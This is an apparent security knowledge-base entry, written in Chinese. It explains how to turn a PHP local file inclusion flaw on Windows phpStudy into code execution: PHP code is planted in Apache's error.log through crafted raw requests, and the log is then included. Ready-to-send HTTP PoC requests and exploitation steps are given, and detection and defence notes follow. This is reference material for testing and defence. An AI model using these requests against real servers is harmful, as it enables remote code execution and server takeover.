---
id: web-php-file-inclusion-apache-error-log-request-path-poisoning
title: Apache error.log 投毒包含：把 PHP 代码放进失败包含的参数/请求路径写入 error_log，再 include error.log getshell
type: scenario
domain: web
path: web/php/file-inclusion
technique: apache-error-log-request-path-poisoning
tags:
- php
- lfi
- file-inclusion
- log-poisoning
- apache
- error-log
- windows
- phpstudy
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1303
  verified_at: '2026-12-15T12:08:23+08:00'
  notes: 已对照原文与全部 39 张图（图文一致）核对：原理、触发条件、PoC 与原文一致；原文未给组件/版本区间，无 CVE。
url: /docs/web/php/file-inclusion/web-php-file-inclusion-apache-error-log-request-path-poisoning/
draft: false
kb_aliases:
- error.log 包含 getshell
- Apache 错误日志投毒
- phpStudy error.log 包含
- Cannot map GET 日志写入
- LFI 包含 error.log
---

## 一句话结论

Windows phpStudy 默认不记 access.log，但存在 Apache error.log（`C:\phpStudy\Apache\logs\error.log`）：用 Burp（绕开浏览器自动 URL 编码）把 `<?php ... ?>` 放进失败包含的 file 参数或请求路径，Apache 的 `Cannot map GET ... to file` 与 PHP 的 `include(): Failed opening '<?php ... ?>' for inclusion` 警告会把 payload 原样写进 error_log，随后 `?file=C:\phpStudy\Apache\logs\error.log` 包含该日志即可执行其中的 PHP 代码 getshell。

## 原理

- Apache 的 error_log 记录两类可由请求带入的文本：① 无法映射的请求路径（`AH00127: Cannot map GET <path> HTTP/1.1 to file`），② PHP 运行期 Warning，如 `PHP Warning: include(): Failed opening '<?php phpinfo();?>' for inclusion (include_path='.;C:\php\pear') in ...\test.php on line 3`——失败包含的 file 参数原文被写进日志（截图 14/15 的 error.log 中可见）。
- 浏览器会自动 URL 编码 `< > ? 空格`（`<?php` 变 `%3C?php`），请求路径进日志的是编码形式；而 PHP Warning 记录的是 include 参数原文，可在日志中留下字面 `<?php ... ?>`，所以要用 Burp/curl 直接发原始报文。
- include 把 error_log 当 PHP 模板解析：普通文本原样输出，`<?php ... ?>` 段被执行 → 任意代码执行。
- 原文在 Windows 7 + phpStudy（Apache 2.4.10 Win32 / PHP 5.3.29）实测：请求带 payload 后 error.log 出现 payload；`?file=C:\phpStudy\Apache\logs\error.log` 页面回显 phpinfo。

## 触发条件

- 存在任意文件包含点可读绝对路径（Windows phpStudy 默认 `C:\phpStudy\Apache\logs\error.log` 存在；Linux 为 `/var/log/apache2/error.log`，Web 进程常因 adm 组权限读不到）。
- 攻击者可用 Burp/curl 发原始请求把 payload 写进 error log（浏览器会自动编码特殊字符）。
- 日志文件对 Web 进程可读、include 未被 open_basedir 阻断。

## 利用步骤

1. Burp 发送带 payload 的请求使其写进 error log：如请求 LFI 页 `GET /test.php?file=<?php phpinfo();?> HTTP/1.1`（include 失败，PHP Warning 把 `<?php phpinfo();?>` 原文写入日志）；或请求 `GET /<?php phpinfo();?> HTTP/1.1` 让 Apache 记录 `Cannot map GET ...`（另见 `%3C` 编码形式）。
2. 查看/确认 error.log 中已出现 payload 行（原文用记事本搜索 phpinfo 确认成功写入）。
3. 请求 `http://target/test.php?file=C:\phpStudy\Apache\logs\error.log`，日志被包含执行，回显 phpinfo / 可取命令回显。

## PoC

```http
GET /test.php?file=<?php phpinfo();?> HTTP/1.1
Host: target
```

```http
GET /<?php phpinfo();?> HTTP/1.1
Host: target
```

```text
http://127.0.0.1:8081/test.php?file=C:\phpStudy\Apache\logs\error.log
```

## 变体与关联

- 访问日志投毒：[[web-php-file-inclusion-access-log-poisoning-webshell]]（access.log + User-Agent/请求行，需 access.log 存在）。
- PHP 错误日志写马（改 error_log 配置落 Web 目录）：[[web-php-file-inclusion-php-error-log-poisoning-webshell]]、[[web-php-file-inclusion-error-log-utf7-include-execute]]。
- 变体：Linux 上 `/var/log/apache2/error.log`（需 www-data 读权限）、nginx error.log；日志轮转文件如 [[web-php-file-inclusion-apache-mod-log-rotate-timestamp-log-poisoning]]。
- 边界：日志不可读/未被记录（日志级别、自定义格式）、open_basedir 限制、或 php-fpm 下 error log 不含请求文本时不成立。

## 检测与防御

- include 参数白名单 + realpath；open_basedir；日志目录不对 Web 用户开放读权限。
- WAF/日志过滤 URL 中的 `<?php` 等标记；Windows 环境不要暴露默认日志路径。
- 检测：Web 请求参数中含 `<?php`；对 `error.log` 的 include 请求；error_log 中出现 PHP 代码片段。
